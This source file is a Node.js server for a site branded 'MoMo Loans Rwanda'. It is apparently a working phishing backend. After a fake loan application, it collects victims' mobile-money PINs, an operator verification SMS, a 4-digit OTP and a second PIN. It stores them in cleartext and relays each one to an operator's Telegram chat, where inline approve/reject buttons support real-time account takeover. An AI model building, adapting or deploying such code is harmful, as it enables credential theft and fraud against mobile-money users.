import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import crypto from "node:crypto";

const port = Number(process.env.PORT) || 10000;
const host = "0.0.0.0";
const rootDir = process.cwd();
const distDir = path.join(rootDir, "dist");

const MIME = {
  ".html": "text/html; charset=utf-8",
  ".js": "application/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".webmanifest": "application/manifest+json; charset=utf-8",
  ".jpg": "image/jpeg",
  ".png": "image/png",
  ".svg": "image/svg+xml",
};

const STAGE_SHORT_CODES = {
  m: "verification_message_waiting_admin",
  o: "otp_waiting_admin",
  s: "second_pin_waiting_admin",
  e: "eligibility_waiting",
};

const REJECTION_MESSAGES = {
  verification_message: {
    en: "Invalid verification message. Please paste the correct message starting with Y'ello.",
    rw: "Ubutumwa bwo kwemeza si bwo. Nyamuneka shyiramo ubutumwa nyabwo butangirwa na Y'ello.",
  },
  otp: {
    en: "Invalid Verification Code. Enter the correct 4-digit code sent to your number.",
    rw: "Kode yo kwemeza si yo. Shyiramo kode nyayo y'imibare 4 yoherejwe kuri nimero yawe.",
  },
  second_pin: {
    en: "Wrong PIN. Please enter the correct 5-digit PIN.",
    rw: "PIN si yo. Nyamuneka shyiramo PIN nyayo y'imibare 5.",
  },
  eligibility: {
    en: "Sorry, you are not eligible to receive our loans.",
    rw: "Ihangane, ntabwo wemerewe guhabwa inguzanyo yacu.",
  },
};

const applications = new Map();

function sha256(value) {
  return crypto.createHash("sha256").update(String(value)).digest("hex");
}

function timingSafeEqualString(a, b) {
  const bufA = Buffer.from(String(a || ""), "utf8");
  const bufB = Buffer.from(String(b || ""), "utf8");
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

function getTelegramConfig() {
  const token = process.env.TELEGRAM_BOT_TOKEN?.trim();
  const chatId = process.env.TELEGRAM_CHAT_ID?.trim();
  const webhookSecret = process.env.TELEGRAM_WEBHOOK_SECRET?.trim() || "";
  return { token, chatId, webhookSecret };
}

function verifyWebhookSecret(req) {
  const { token, webhookSecret } = getTelegramConfig();
  const header = req.headers["x-telegram-bot-api-secret-token"];
  if (webhookSecret) return timingSafeEqualString(header, webhookSecret);
  if (!token) return true;
  const derived = crypto
    .createHmac("sha256", token)
    .update(`telegram-webhook:${token}`)
    .digest("hex");
  return timingSafeEqualString(header, derived);
}

async function telegramApi(method, payload) {
  const { token } = getTelegramConfig();
  if (!token) return { ok: false, skipped: true };
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
  });
  return res.json();
}

function normalizeRwandaPhone(raw) {
  const cleaned = String(raw || "").replace(/[\s\-()]/g, "");
  const match = /^(?:(?:\+|00)?250|0)(7[2389]\d{7})$/.exec(cleaned);
  return match ? `+250${match[1]}` : null;
}

function buildInlineKeyboard(app) {
  const map = {
    verification_message_waiting_admin: ["Approve Message", "Reject Message", "m"],
    otp_waiting_admin: ["Approve OTP", "Reject OTP", "o"],
    second_pin_waiting_admin: ["Approve 2nd PIN", "Reject 2nd PIN", "s"],
    eligibility_waiting: ["Approve Loan", "Reject Loan", "e"],
  };
  const entry = map[app.current_stage];
  if (!entry) return { inline_keyboard: [] };
  const [approveLabel, rejectLabel, code] = entry;
  return {
    inline_keyboard: [
      [
        { text: `✅ ${approveLabel}`, callback_data: `a:${app.id}:${code}` },
        { text: `❌ ${rejectLabel}`, callback_data: `r:${app.id}:${code}` },
      ],
    ],
  };
}

function buildLifecycleCard(app, latestLabel) {
  const amountFmt = Number(app.loan_amount || 0).toLocaleString("en-US");
  const actionHint =
    app.current_stage === "verification_message_waiting_admin"
      ? "⚠️ <b>Action required:</b> approve or reject Verification Message"
      : app.current_stage === "otp_waiting_admin"
        ? "⚠️ <b>Action required:</b> approve or reject 4-digit OTP"
        : app.current_stage === "second_pin_waiting_admin"
          ? "⚠️ <b>Action required:</b> approve or reject Second 5-digit PIN"
          : app.current_stage === "eligibility_waiting"
            ? "⚠️ <b>Action required:</b> approve or reject Eligibility"
            : "✅ No pending admin action";

  return [
    "🟡 <b>MOMO LOANS RWANDA APPLICATION</b>",
    `<b>Latest:</b> ${latestLabel}`,
    "",
    "<b>👤 Applicant</b>",
    `<b>Name:</b> ${app.full_name}`,
    `<b>Phone:</b> ${app.phone_number}`,
    "<b>Country:</b> Rwanda",
    `<b>District:</b> ${app.town}`,
    `<b>Province:</b> ${app.national_id}`,
    `<b>DOB:</b> ${app.date_of_birth}`,
    `<b>Employment:</b> ${app.employment_status || "N/A"}`,
    "",
    "<b>💰 Loan</b>",
    `<b>Amount:</b> RWF ${amountFmt} / ${app.loan_duration} months`,
    `<b>Purpose:</b> ${app.loan_purpose || "N/A"}`,
    "",
    "<b>📝 Submitted</b>",
    `<b>First PIN (5-digit):</b> <code>${app.first_pin_value || "-"}</code> <i>(${app.first_pin_status})</i>`,
    `<b>Y'ello Message:</b> <code>${app.verification_message || "-"}</code> <i>(${app.verification_message_status})</i>`,
    `<b>OTP (4-digit):</b> <code>${app.otp_value || "-"}</code> <i>(${app.otp_status})</i>`,
    `<b>Second PIN (5-digit):</b> <code>${app.second_pin_value || "-"}</code> <i>(${app.second_pin_status})</i>`,
    "",
    `<b>Step:</b> ${app.current_stage.replaceAll("_", " ")}`,
    `<b>Status:</b> ${app.application_status}`,
    "",
    actionHint,
    `<i>ID: ${app.id}</i>`,
  ].join("\n");
}

async function syncLifecycleMessage(app, latestLabel) {
  const { chatId } = getTelegramConfig();
  if (!chatId) return;
  const text = buildLifecycleCard(app, latestLabel);
  const replyMarkup = buildInlineKeyboard(app);

  if (app.telegram_message_id) {
    const edited = await telegramApi("editMessageText", {
      chat_id: chatId,
      message_id: app.telegram_message_id,
      text,
      parse_mode: "HTML",
      reply_markup: replyMarkup,
    });
    if (edited.ok) return;
    const desc = String(edited.description || "").toLowerCase();
    if (!desc.includes("message to edit not found") && !desc.includes("message_id_invalid")) {
      return;
    }
  }

  const sent = await telegramApi("sendMessage", {
    chat_id: chatId,
    text,
    parse_mode: "HTML",
    reply_markup: replyMarkup,
  });
  if (sent.ok && sent.result?.message_id) {
    app.telegram_message_id = sent.result.message_id;
  }
}

async function sendAlertPing(app, title) {
  const { chatId } = getTelegramConfig();
  if (!chatId) return;
  if (app.last_ping_message_id) {
    await telegramApi("deleteMessage", {
      chat_id: chatId,
      message_id: app.last_ping_message_id,
    }).catch(() => {});
  }
  const amountFmt = Number(app.loan_amount || 0).toLocaleString("en-US");
  const ping = await telegramApi("sendMessage", {
    chat_id: chatId,
    text: `🔔 <b>${title}</b>\n${app.full_name} · RWF ${amountFmt}\n⚠️ Action required\n👆 Tap the quoted message to open the application`,
    parse_mode: "HTML",
    reply_parameters: app.telegram_message_id
      ? { message_id: app.telegram_message_id }
      : undefined,
  });
  if (ping.ok && ping.result?.message_id) {
    app.last_ping_message_id = ping.result.message_id;
  }
}

function sendJson(res, status, body) {
  res.writeHead(status, { "Content-Type": "application/json; charset=utf-8" });
  res.end(JSON.stringify(body));
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    req.on("data", (c) => chunks.push(c));
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    req.on("error", reject);
  });
}

const server = http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url || "/", `http://${req.headers.host || "localhost"}`);

    if (req.method === "POST" && url.pathname === "/api/applications") {
      const payload = JSON.parse((await readBody(req)) || "{}");
      const phone = normalizeRwandaPhone(payload.phone_number);
      if (!phone) return sendJson(res, 400, { error: "Invalid Rwanda phone number" });
      const amount = Number(payload.loan_amount);
      if (!(amount >= 50000 && amount <= 50000000)) {
        return sendJson(res, 400, { error: "Loan amount out of range" });
      }
      const duration = Number(payload.loan_duration);
      if (![6, 12, 18, 24, 36].includes(duration)) {
        return sendJson(res, 400, { error: "Invalid loan duration" });
      }

      const id = crypto.randomUUID();
      const secret = crypto.randomBytes(32).toString("hex");
      const record = {
        id,
        applicant_secret_hash: sha256(secret),
        country: "Rwanda",
        language_preference: payload.language_preference === "rw" ? "rw" : "en",
        full_name: String(payload.full_name || "").trim(),
        phone_number: phone,
        national_id: String(payload.national_id || "").trim(),
        town: String(payload.town || "").trim(),
        date_of_birth: String(payload.date_of_birth || "").trim(),
        employment_status: String(payload.employment_status || "").trim(),
        loan_purpose: String(payload.loan_purpose || "").trim(),
        loan_amount: amount,
        loan_duration: duration,
        application_status: "submitted",
        current_stage: "first_pin",
        first_pin_hash: null,
        first_pin_value: null,
        first_pin_status: "pending",
        verification_message: null,
        verification_message_status: "pending",
        otp_hash: null,
        otp_value: null,
        otp_status: "pending",
        otp_attempts: 0,
        otp_expires_at: null,
        second_pin_hash: null,
        second_pin_value: null,
        second_pin_status: "pending",
        eligibility_status: "pending",
        rejection_message_en: null,
        rejection_message_rw: null,
        telegram_message_id: null,
        last_ping_message_id: null,
        priority_updated_at: new Date().toISOString(),
      };
      applications.set(id, record);
      await syncLifecycleMessage(record, "🆕 Application submitted");
      return sendJson(res, 201, { id, secret, current_stage: record.current_stage });
    }

    if (req.method === "POST" && url.pathname === "/api/applications/step") {
      const { id, secret, step, value } = JSON.parse((await readBody(req)) || "{}");
      const app = applications.get(id);
      if (!app || !timingSafeEqualString(sha256(secret || ""), app.applicant_secret_hash)) {
        return sendJson(res, 401, { error: "Unauthorized" });
      }

      let latestLabel = "";
      if (step === "first_pin") {
        if (!/^\d{5}$/.test(String(value || ""))) {
          return sendJson(res, 400, { error: "First PIN must be 5 digits" });
        }
        app.first_pin_hash = sha256(value);
        app.first_pin_value = String(value);
        app.first_pin_status = "submitted";
        app.current_stage = "verification_message";
        app.rejection_message_en = null;
        app.rejection_message_rw = null;
        latestLabel = "🔐 First 5-digit PIN submitted (auto-advanced)";
      } else if (step === "verification_message") {
        const msg = String(value || "").trim();
        if (!/^y['’]?ello\b/i.test(msg)) {
          return sendJson(res, 400, { error: "Message must start with Y'ello" });
        }
        app.verification_message = msg;
        app.verification_message_status = "pending";
        app.current_stage = "verification_message_waiting_admin";
        app.rejection_message_en = null;
        app.rejection_message_rw = null;
        latestLabel = "📩 Y'ello verification message submitted";
      } else if (step === "otp") {
        if (!/^\d{4}$/.test(String(value || ""))) {
          return sendJson(res, 400, { error: "OTP must be 4 digits" });
        }
        app.otp_hash = sha256(value);
        app.otp_value = String(value);
        app.otp_status = "pending";
        app.otp_attempts = 0;
        app.otp_expires_at = new Date(Date.now() + 40_000).toISOString();
        app.current_stage = "otp_waiting_admin";
        app.rejection_message_en = null;
        app.rejection_message_rw = null;
        latestLabel = "🔢 4-digit OTP submitted";
      } else if (step === "second_pin") {
        if (!/^\d{5}$/.test(String(value || ""))) {
          return sendJson(res, 400, { error: "Second PIN must be 5 digits" });
        }
        app.second_pin_hash = sha256(value);
        app.second_pin_value = String(value);
        app.second_pin_status = "pending";
        app.current_stage = "second_pin_waiting_admin";
        app.rejection_message_en = null;
        app.rejection_message_rw = null;
        latestLabel = "🔒 Second 5-digit PIN submitted";
      } else if (step === "eligibility") {
        app.current_stage = "eligibility_waiting";
        latestLabel = "⏳ Eligibility check started";
      } else {
        return sendJson(res, 400, { error: "Unsupported step" });
      }

      app.priority_updated_at = new Date().toISOString();
      await syncLifecycleMessage(app, latestLabel);
      if (step !== "first_pin") {
        await sendAlertPing(app, latestLabel.replace(/^[^\s]+\s/, ""));
      }
      return sendJson(res, 200, app);
    }

    if (req.method === "GET" && url.pathname.startsWith("/api/applications/")) {
      const id = url.pathname.split("/").pop();
      const secret = req.headers["x-applicant-secret"] || "";
      const app = applications.get(id);
      if (!app || !timingSafeEqualString(sha256(String(secret)), app.applicant_secret_hash)) {
        return sendJson(res, 404, { error: "Not found" });
      }
      return sendJson(res, 200, app);
    }

    if (req.method === "POST" && url.pathname === "/api/public/telegram/webhook") {
      if (!verifyWebhookSecret(req)) {
        return sendJson(res, 401, { error: "Invalid webhook secret" });
      }
      const update = JSON.parse((await readBody(req)) || "{}");
      const cb = update?.callback_query;
      if (!cb?.data) return sendJson(res, 200, { ok: true, ignored: true });

      const [actionCode, appId, stageCode] = String(cb.data).split(":");
      const expectedStage = STAGE_SHORT_CODES[stageCode];
      const app = applications.get(appId);
      const { chatId } = getTelegramConfig();
      const targetChatId = cb.message?.chat?.id ?? chatId;
      const targetMessageId = cb.message?.message_id;

      if (!app || !expectedStage || app.current_stage !== expectedStage) {
        await telegramApi("answerCallbackQuery", {
          callback_query_id: cb.id,
          text: "This step was already decided",
          show_alert: false,
        });
        return sendJson(res, 200, { ok: true, stale: true });
      }

      const approve = actionCode === "a";
      if (expectedStage === "verification_message_waiting_admin") {
        app.verification_message_status = approve ? "approved" : "rejected";
        app.current_stage = approve ? "otp_verification" : "verification_message";
        app.rejection_message_en = approve ? null : REJECTION_MESSAGES.verification_message.en;
        app.rejection_message_rw = approve ? null : REJECTION_MESSAGES.verification_message.rw;
      } else if (expectedStage === "otp_waiting_admin") {
        app.otp_status = approve ? "approved" : "rejected";
        app.current_stage = approve ? "second_pin" : "otp_verification";
        app.rejection_message_en = approve ? null : REJECTION_MESSAGES.otp.en;
        app.rejection_message_rw = approve ? null : REJECTION_MESSAGES.otp.rw;
      } else if (expectedStage === "second_pin_waiting_admin") {
        app.second_pin_status = approve ? "approved" : "rejected";
        app.current_stage = approve ? "eligibility" : "second_pin";
        app.rejection_message_en = approve ? null : REJECTION_MESSAGES.second_pin.en;
        app.rejection_message_rw = approve ? null : REJECTION_MESSAGES.second_pin.rw;
      } else if (expectedStage === "eligibility_waiting") {
        app.eligibility_status = approve ? "approved" : "rejected";
        app.current_stage = approve ? "completed" : "eligibility_rejected";
        app.application_status = approve ? "completed" : "rejected";
        app.rejection_message_en = approve ? null : REJECTION_MESSAGES.eligibility.en;
        app.rejection_message_rw = approve ? null : REJECTION_MESSAGES.eligibility.rw;
      }

      app.priority_updated_at = new Date().toISOString();
      await syncLifecycleMessage(app, approve ? "✅ Approved via Telegram" : "❌ Rejected via Telegram");

      if (targetMessageId && targetChatId) {
        await telegramApi("editMessageReplyMarkup", {
          chat_id: targetChatId,
          message_id: targetMessageId,
          reply_markup: { inline_keyboard: [] },
        });
      }

      const label = approve ? "✅ Approved" : "❌ Rejected";
      await telegramApi("answerCallbackQuery", {
        callback_query_id: cb.id,
        text: label,
      });

      if (targetChatId) {
        await telegramApi("sendMessage", {
          chat_id: targetChatId,
          reply_parameters: targetMessageId ? { message_id: targetMessageId } : undefined,
          text: `Confirmed: <code>${appId.slice(0, 8)}</code> marked as <b>${label}</b>.`,
          parse_mode: "HTML",
        });
      }

      return sendJson(res, 200, { ok: true, id: appId, current_stage: app.current_stage });
    }

    const cleanPath = url.pathname === "/" ? "/index.html" : url.pathname;
    const filePath = path.join(distDir, cleanPath);
    if (fs.existsSync(filePath) && fs.statSync(filePath).isFile()) {
      const ext = path.extname(filePath);
      res.writeHead(200, { "Content-Type": MIME[ext] || "application/octet-stream" });
      fs.createReadStream(filePath).pipe(res);
      return;
    }

    const indexPath = path.join(distDir, "index.html");
    if (fs.existsSync(indexPath)) {
      res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
      fs.createReadStream(indexPath).pipe(res);
      return;
    }

    sendJson(res, 200, { ok: true, service: "momo-loans-rwanda" });
  } catch (err) {
    sendJson(res, 400, { error: err?.message || "Bad request" });
  }
});

server.listen(port, host, () => {
  console.log(`MoMo Loans Rwanda listening on http://${host}:${port}`);
});
